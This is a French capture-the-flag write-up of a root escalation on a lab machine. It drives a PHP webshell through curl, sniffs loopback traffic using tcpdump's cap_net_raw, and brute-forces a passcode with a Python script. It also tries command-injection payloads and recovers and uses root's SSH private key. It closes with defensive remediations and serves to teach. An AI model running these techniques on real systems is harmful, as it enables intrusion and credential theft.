# Too Far Gone — #2 : Élévation de privilèges vers root

- **Catégorie :** web / post-exploitation (élévation de privilèges Linux)
- **Difficulté :** insane (2500 pts)
- **Cible :** `10.10.0.21` (alexandria)
- **Objectif :** récupérer le `root.txt`
- **Flag :** `EPI{********}`

---

## Point de départ

Ce writeup couvre **uniquement la seconde étape** du challenge : le passage du foothold `www-data` jusqu'à `root`. La première étape (récupération du `user.txt`) est traitée dans le writeup #1 et n'est rappelée ici que pour le contexte : l'injection SQL du formulaire `config.php` avait permis d'écrire un webshell PHP (`/var/www/html/s.php`) sur la cible via `INTO OUTFILE`, offrant une **exécution de commandes arbitraires en tant que `www-data`** au travers d'une simple requête HTTP.

Tout ce qui suit part donc de ce webshell. Pour rendre les commandes lisibles, on l'enveloppe dans une petite fonction bash côté Kali, qui envoie la commande dans le paramètre GET `c` et récupère la sortie :

```bash
IP=10.10.0.21
cmd(){ curl -s -G "http://$IP/s.php" --data-urlencode "c=$*"; }
```

Toute la suite de l'exploitation passe par `cmd "<commande exécutée en www-data sur la cible>"`.

---

## Résumé de la chaîne d'exploitation

```
Foothold www-data (webshell s.php — cf. writeup #1)
  └─> Énumération interne (ss -tlnp) → service root en loopback 127.0.0.1:7777 (Flask/Werkzeug)
        │      "This is alexandria private channel, please input the passcode."
        │      + processus root : /root/scripts/alexandria.py et /root/scripts/scout.py
        └─> Fausses pistes écartées (hospital.conf non lu par 7777, injection via scout,
        │    passcode dans le PATH de l'URL, units systemd → /dev/null, rien de writable utile)
        └─> getcap → /usr/bin/tcpdump possède cap_net_raw  →  sniff de l'interface lo
              └─> scout.py (root, UA « Alexandria-Scout/6.1 ») interroge en boucle
              │    GET /?admin=1_m_No7_73h_9OoD_9Uy_4NYmoR3  (passcode volontairement tronqué)
              │    →  nom du paramètre = admin, et valeur presque complète capturée en clair
              └─> Rejeu : « almost good, did you get the memo about the two added characters? »
                    └─> Brute-force des 2 derniers caractères → passcode = 1_m_No7_73h_9OoD_9Uy_4NYmoR3@!
                          └─> Le canal privé renvoie la CLÉ PRIVÉE RSA de root
                                └─> ssh -i root@alexandria  →  root.txt  🏁
```

---

## Techniques utilisées

- Énumération de services internes (ports en écoute sur la loopback) après obtention d'un RCE.
- Analyse des processus root et des *capabilities* Linux (`getcap`) pour trouver un vecteur d'escalade.
- Sniffing du trafic **loopback** en abusant de la capability `cap_net_raw` portée par `tcpdump`.
- Capture de credentials transitant en clair sur un canal HTTP interne (localhost).
- Brute-force ciblé (seulement 2 caractères inconnus) contre un oracle d'authentification.
- Récupération d'une clé privée exposée puis connexion SSH par clé.
- Documentation systématique des fausses pistes pour ne pas les refaire.

## Outils utilisés

`curl` (webshell), `ss`, `ps`, `find`, `getcap`, `tcpdump`, `python3` (`urllib`), `base64`, `rsync`, `ssh`

---

## 1. Énumération interne depuis le foothold

Le scan Nmap externe (writeup #1) ne montrait que `22/tcp`, `80/tcp` et `873/tcp` (rsync). Une fois le RCE `www-data` obtenu, la première chose à faire est de regarder ce que la machine écoute **de l'intérieur** : des services liés à `127.0.0.1` sont invisibles depuis l'extérieur mais accessibles localement.

```bash
cmd "ss -tlnp"
```

```
State   Recv-Q  Send-Q   Local Address:Port    Peer Address:Port
LISTEN  0       128            0.0.0.0:22           0.0.0.0:*
LISTEN  0       511            0.0.0.0:80           0.0.0.0:*
LISTEN  0       5            0.0.0.0:873           0.0.0.0:*
LISTEN  0       128          127.0.0.1:7777         0.0.0.0:*
LISTEN  0       80           127.0.0.1:3306         0.0.0.0:*
```

**Analyse :** deux services sont bind **uniquement sur la loopback**, donc absents du scan externe : MySQL (`3306`, déjà connu de l'étape 1) et surtout un service mystérieux sur `7777`. On identifie ensuite les processus qui tournent en `root` :

```bash
cmd "ps -eo pid,user,cmd --sort=pid | grep -Ei 'python|7777|scout|alexandria' | grep -v grep"
```

```
  209 root     python3 /root/scripts/alexandria.py
  210 root     python3 /root/scripts/scout.py
```

**Analyse :** le service sur `7777` est très probablement `alexandria.py`, exécuté **en root**. À côté, un second script root, `scout.py`, dont le rôle est inconnu — le nom (« scout », l'éclaireur) suggère un composant qui va *chercher* quelque chose périodiquement. Les deux scripts sont dans `/root/scripts/` (mode `700`), donc **illisibles** par `www-data` : impossible de lire le code source directement. Il faut comprendre le service par son comportement réseau.

---

## 2. Cartographie du service `alexandria` (port 7777)

On interroge le service localement, toujours au travers du webshell.

```bash
cmd "curl -s -i -m5 http://127.0.0.1:7777/; echo; echo '--- POST ---'; curl -s -o /dev/null -w '%{http_code}\n' -m5 -X POST http://127.0.0.1:7777/; echo '--- /test ---'; curl -s -o /dev/null -w '%{http_code}\n' -m5 http://127.0.0.1:7777/test"
```

```
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.13.5
Content-Type: text/html; charset=utf-8

This is alexandria private channel, please input the passcode.
--- POST ---
405
--- /test ---
404
```

**Analyse :** c'est une application **Flask** (bannière `Werkzeug`). La racine `/` répond `200` avec un message invitant à fournir un *passcode*. `POST` renvoie `405 Method Not Allowed` (la route n'accepte que `GET`), et un chemin quelconque comme `/test` renvoie `404`. Le service attend donc un passcode fourni **en GET**, sous une forme qu'on ne connaît pas encore (paramètre ? chemin ?). Tout le reste de l'étape consiste à trouver **comment** soumettre le passcode et **quelle** est sa valeur.

---

## 3. Fausses pistes écartées

Cette box multiplie les leurres. Documenter ce qui **ne marche pas** fait partie du raisonnement et évite d'y revenir.

### 3.1 `hospital.conf` n'est pas lu en direct par le service 7777

On contrôle `/var/confs/hospital.conf` via le module rsync anonyme R/W « Conf » (writeup #1). Hypothèse naturelle : `alexandria.py` lit ce fichier. On casse volontairement la conf et on observe.

```bash
# on pousse une conf invalide puis on re-teste la porte web et le service 7777
rsync -q /tmp/broken.conf $IP::Conf/hospital.conf
cmd "curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:80/door/; curl -s -m5 http://127.0.0.1:7777/"
```

```
403                # la porte web (door) repasse en 403 : elle, lit bien la conf
This is alexandria private channel, please input the passcode.   # 7777 inchangé
```

**Analyse :** casser la conf impacte la **porte web** (`config.php`, étape 1) mais **pas** le service `7777`, qui continue de répondre normalement. Donc `alexandria.py` ne lit pas `hospital.conf`. Les champs `user`/`password`/`Local` de ce fichier ne servent pas au canal privé.

> Leçon : ne pas supposer qu'un fichier de config qu'on maîtrise est consommé par *tous* les composants ; le vérifier par un test destructif réversible.

### 3.2 Injection de commande via `scout.py` (par la conf)

Puisque `scout.py` pourrait consommer la conf, on tente une injection de commande dans les champs `user`/`password`, avec trois syntaxes (`;`, `$()`, backticks), la charge recopiant `root.txt` vers `/var/confs` (lisible par nous via rsync), et on surveille 2 minutes.

```bash
# conf piégée poussée via rsync + watcher rsync en arrière-plan
# payload type : user=rick;cp /root/root.txt /var/confs/RF_semi;chmod 644 ...
cat /tmp/scout.log
```

```
[5s] rien
...
[120s] rien
=== fini ===
```

**Analyse :** aucun fichier `RF_*` n'apparaît : `scout.py` **n'exécute pas** le contenu de la conf dans un shell. Injection par la conf → impasse.

### 3.3 Le passcode n'est pas dans le chemin de l'URL

`/` répond mais `/xxx` renvoie `404`. On teste l'hypothèse d'une route `@app.route('/<passcode>')` en brute-forçant des mots du thème *The Walking Dead* et les secrets connus, directement dans le chemin.

```bash
cmd 'for w in carl rick negan glenn michonne daryl alexandria terminus sanctuary hilltop kingdom walkers MYSECRET123 ...; do c=$(curl -s -o /dev/null -w "%{http_code}" -m3 "http://127.0.0.1:7777/$w"); [ "$c" = 404 ] || echo "PATH /$w => HTTP $c"; done; echo DONE'
```

```
DONE          # tout en 404 : aucun chemin valide
```

**Analyse :** le passcode ne passe pas par le chemin. Il reste l'hypothèse d'un **paramètre GET**, mais on ignore encore son nom.

### 3.4 Fichiers writable & mécanisme d'init

Recherche classique de vecteurs www-data → root : fichiers écrivables par `www-data` exécutés par root, cron, sudoers, units systemd.

```bash
cmd "find / -writable -not -path '/proc/*' 2>/dev/null | grep -vE '^/tmp|^/run|^/dev|^/var/cache' | head"
cmd "ls -la /usr/lib/systemd/system/sudo.service; ps -p 1 -o comm=; ls /etc/service 2>&1"
```

```
/var/www/html/...              # nos propres fichiers web
/usr/lib/systemd/system/sudo.service  (writable)
...
lrwxrwxrwx 1 root root 9 ... /usr/lib/systemd/system/sudo.service -> /dev/null   # unit MASQUÉE
bash                            # PID 1 = /root/scripts/init.sh (pas systemd !)
ls: cannot access '/etc/service': No such file or directory
```

**Analyse :** les fichiers `.service` « writable » sont en réalité des **symlinks vers `/dev/null`** (units masquées) — les écrire ne sert à rien. De plus la machine **n'est pas bootée sous systemd** (PID 1 = `init.sh`), et aucune arborescence de services runit exploitable n'existe. Rien d'écrivable dans `/etc`, pas de cron ni de sudoers exploitable. Les gains « faciles » www-data → root sont épuisés : il faut revenir au **canal `7777`** et comprendre comment `scout.py` lui parle.

---

## 4. La capability `tcpdump` : écoute du trafic loopback

Un détail relevé pendant l'énumération des capabilities devient la clé : `tcpdump` porte `cap_net_raw`, donc `www-data` peut **capturer du trafic réseau** sans être root. Et le processus `scout.py` (« l'éclaireur ») tourne en root : s'il interroge périodiquement `alexandria:7777` avec le bon passcode, on peut le **capturer en clair** sur l'interface loopback.

```bash
cmd "getcap /usr/bin/tcpdump"
```

```
/usr/bin/tcpdump cap_net_raw=ep
```

**Explication :** `cap_net_raw` autorise l'ouverture de sockets raw (donc la capture de paquets) sans privilèges root. C'est une mauvaise configuration : cette capability sur un binaire aussi puissant que `tcpdump` permet à n'importe quel utilisateur de sniffer *tout* le trafic de la machine, y compris le trafic interne `127.0.0.1` où transitent souvent des secrets « supposés protégés ».

On lance une capture de 90 s en arrière-plan sur `lo`, filtrée sur le port 7777 (et 873 par acquit de conscience) :

```bash
cmd "nohup timeout 95 tcpdump -i lo -A -n -s0 -l 'tcp port 7777 or tcp port 873' >/tmp/cap.txt 2>/tmp/cap.err & echo started"
# ... attendre ~95 s ...
cmd "cat /tmp/cap.txt | grep -aE 'GET|HTTP|admin|Alexandria' | head -20"
```

```
........GET /?admin=1_m_No7_73h_9OoD_9Uy_4NYmoR3 HTTP/1.1
User-Agent: Alexandria-Scout/6.1
Accept: */*
........HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.13.5
Content-Type: text/html; charset=utf-8
```

**Explication des options :** `-i lo` capture la loopback, `-A` affiche le contenu ASCII des paquets (on voit le HTTP en clair), `-n` évite la résolution DNS, `-s0` capture le paquet entier, `-l` met la sortie en ligne-tamponnée pour l'écrire au fil de l'eau. `timeout 95` + `nohup ... &` permettent de lancer la capture sans bloquer et de la récupérer ensuite.

**Ce qu'on apprend :** `scout.py` (User-Agent `Alexandria-Scout/6.1`) interroge en boucle le canal privé. On récupère deux informations capitales :

- le passcode se soumet dans le **paramètre GET `admin`** (et pas « passcode », comme le prompt le laissait croire — c'était un leurre) ;
- la valeur envoyée par scout est **`1_m_No7_73h_9OoD_9Uy_4NYmoR3`** (leetspeak de *« I'm Not the Good Guy Anymore »*, la réplique de Negan — cohérent avec le thème).

---

## 5. Rejeu du passcode capturé — l'indice des « two added characters »

On rejoue la requête exacte de scout, avec le bon nom de paramètre :

```bash
cmd "curl -s -m5 -i -G 'http://127.0.0.1:7777/' --data-urlencode 'admin=1_m_No7_73h_9OoD_9Uy_4NYmoR3'"
```

```
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.13.5
Content-Length: 84
Connection: close

Passcode invalid, almost good, did you get the memo about the two added characters?
```

**Analyse :** le paramètre `admin` est bien le bon, mais la valeur est **« presque » juste**. Le serveur nous livre lui-même l'indice : le vrai passcode = la valeur envoyée par scout **+ 2 caractères ajoutés** à la fin. Autrement dit, `scout.py` envoie sciemment une version **tronquée** du passcode (un leurre destiné à quiconque se contenterait de rejouer la capture). Il faut donc retrouver les **2 derniers caractères**.

---

## 6. Brute-force des 2 caractères manquants

Deux caractères inconnus sur un jeu réduit, c'est un espace de recherche minuscule : on brute-force directement contre l'oracle. Comme le service n'écoute que sur `127.0.0.1`, on exécute le brute **sur la cible** (via le webshell), en poussant un petit script Python encodé en base64 puis lancé en arrière-plan.

```python
import urllib.request, urllib.parse, string
base  = "1_m_No7_73h_9OoD_9Uy_4NYmoR3"
chars = string.ascii_letters + string.digits + "_!?.-#@$%&*+=()"
found = None
for a in chars:
  for b in chars:
    v = base + a + b
    u = "http://127.0.0.1:7777/?admin=" + urllib.parse.quote(v, safe="")
    try:
      r = urllib.request.urlopen(u, timeout=2).read().decode()
    except Exception:
      continue
    if "invalid" not in r.lower() and "input the passcode" not in r.lower():
      open("/tmp/brute.out", "w").write(v + "\n\n" + r)
      found = v
      break
  if found:
    break
open("/tmp/brute.done", "w").write(found or "NOHIT")
```

Déploiement et récupération du résultat :

```bash
B64=$(printf '%s' "$PY" | base64 -w0)
cmd "echo $B64 | base64 -d > /tmp/b.py; nohup python3 /tmp/b.py >/tmp/b.log 2>&1 & echo brute_started"
# ... attendre ~30-40 s ...
cmd "cat /tmp/brute.done; echo ---; cat /tmp/brute.out"
```

```
1_m_No7_73h_9OoD_9Uy_4NYmoR3@!
---
1_m_No7_73h_9OoD_9Uy_4NYmoR3@!

Passcode valid, here the protected access:
-----BEGIN RSA PRIVATE KEY-----
MIIEowIBAAKCAQEAtb/gJ/0hjWELlcYLzexponv3FWbz1r4g9w4htwEWqvbFfoxb
JKPi0xzn+gTEqi8I0uKW+gILfRG03gtv2RrMYPNK2exLuWqnb9ZPyLD3xETtollU
... (clé RSA complète, 27 lignes) ...
gOFPkMMr6+LJjvzfFZqaGwHFuT0W44THPSRNfuWaoTqnF/7KhrWy
-----END RSA PRIVATE KEY-----
```

**Explication :** l'oracle distingue trois réponses (`input the passcode` = vide, `invalid` = mauvais, sinon = **succès**). Le script s'arrête dès qu'une réponse ne contient ni `invalid` ni le prompt initial. Les 2 caractères manquants sont **`@!`**, d'où le passcode complet :

**Passcode obtenu :** `1_m_No7_73h_9OoD_9Uy_4NYmoR3@!`

Avec le bon passcode, le « canal privé » d'alexandria ne renvoie pas un flag ni un shell, mais **la clé privée RSA de `root`** — c'est le vecteur d'escalade final.

---

## 7. Connexion SSH root & récupération du flag

On sauvegarde la clé côté Kali, on lui donne des permissions correctes (`600`, sinon SSH la refuse), et on se connecte en `root` par clé (le port `22` était ouvert dès le scan initial). On récupère la clé directement depuis le canal via le webshell :

```bash
cmd "curl -s -m5 -G 'http://127.0.0.1:7777/' --data-urlencode 'admin=1_m_No7_73h_9OoD_9Uy_4NYmoR3@!'" \
  | sed -n '/BEGIN RSA/,/END RSA/p' > /tmp/root_key
chmod 600 /tmp/root_key
ssh -i /tmp/root_key -o StrictHostKeyChecking=no -o PasswordAuthentication=no root@$IP 'id; hostname; cat /root/root.txt'
```

```
uid=0(root) gid=0(root) groups=0(root)
alexandria
EPI{********}
```

**Explication :** `sed -n '/BEGIN RSA/,/END RSA/p'` isole proprement le bloc de la clé dans la réponse HTTP. `-o PasswordAuthentication=no` force l'authentification par clé (on veut valider que c'est bien la clé qui ouvre l'accès). `id` confirme `uid=0` : on est **root**.

```bash
cat /root/root.txt
```

```
EPI{********}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Capability `cap_net_raw` sur `tcpdump`** : ne jamais attribuer de capability réseau à un binaire d'analyse accessible aux comptes non privilégiés. La retirer (`setcap -r /usr/bin/tcpdump`) et réserver la capture de paquets à root. C'est la faille pivot de toute cette étape.
- **Secrets en clair sur la loopback** : le trafic interne n'est pas « privé ». Le passcode et la clé privée transitent en clair sur `lo`, capturables par tout processus disposant de `cap_net_raw`. Chiffrer (TLS) même en interne, ou ne pas faire transiter de secret réutilisable.
- **Passcode statique = mot de passe** : un secret partagé rejouable protège mal un service. Utiliser une authentification mutuelle forte (mTLS, tokens à durée de vie courte) plutôt qu'un passcode fixe passé en paramètre GET (qui finit en clair dans les logs et le trafic).
- **Oracle verbeux** : le message « almost good … two added characters » divulgue la structure du secret et réduit drastiquement l'espace de brute-force. Un service d'authentification doit renvoyer une réponse **binaire et constante** (succès/échec), sans indice sur la proximité de la valeur.
- **Clé privée servie par une application** : aucune application ne devrait exposer la clé privée SSH de root, quel que soit le niveau d'authentification. Cloisonner les secrets (vault), et interdire le login SSH root direct (`PermitRootLogin no`).
- **Exposition d'un service root en loopback + RCE www-data** : le service `7777` tournait en root et devenait attaquable dès qu'un attaquant obtenait un pied local. Faire tourner les services avec le moindre privilège (utilisateur dédié, pas root) et segmenter, pour qu'un RCE www-data ne donne pas accès à un canal privilégié.
